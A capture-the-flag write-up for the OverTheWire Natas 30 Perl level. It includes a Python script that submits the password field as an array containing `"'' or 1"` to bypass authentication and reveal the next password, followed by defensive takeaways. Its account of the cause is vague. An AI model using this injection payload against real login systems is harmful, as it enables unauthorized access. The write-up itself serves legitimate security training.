# Natas 30 → Level 31

## Level Task
Find the Natas 31 password. This level is also written in Perl.

## My Understanding
The vulnerability lies in how the `password` field is processed. If the backend code uses Perl's string comparison/equality operators on the `password` parameter without checking that it's actually a scalar string, submitting an array (multiple values for the same field) instead of a plain string can cause the comparison logic to behave unexpectedly — effectively breaking the intended password check and causing the backend to execute its success path, revealing the password.

## Solution
```python
import requests

url = "http://natas30.natas.labs.overthewire.org/index.pl"
username = "natas30"
password = "[CURRENT-LEVEL_PASSWORD]"

session = requests.Session()
session.auth = (username, password)
args = {"username": "natas31", "password": ["'' or 1", 2]}
response = session.post(url, data=args)
print(response.text)
```

## Command Breakdown
- `url` — the target Perl script endpoint.
- `username`, `password` — current-level credentials for HTTP Basic Auth.
- `session = requests.Session()` — opens a session to send the request.
- `session.auth = (username, password)` — attaches Basic Auth credentials to the session.
- `args = {"username": "natas31", "password": ["'' or 1", 2]}` — crafts the POST body; critically, `password` is supplied as a *list/array* of two values (`"'' or 1"` and `2`) instead of a single string, exploiting how the backend's comparison/query logic mishandles non-scalar input for that field.
- `response = session.post(url, data=args)` — sends the crafted multi-value POST request.
- `print(response.text)` — prints the response, which reveals the password once the broken comparison allows the backend to succeed.

## Key Takeaways
- Backend code must strictly validate that expected scalar parameters (like a password field) actually arrive as scalars, not arrays or other unexpected types.
- Perl (like PHP) has its own quirks around type coercion and context-sensitive evaluation that can be abused similarly to PHP type-juggling bugs.
- Testing unexpected input shapes (arrays instead of strings, objects instead of primitives, etc.) is a valuable general technique across many backend languages.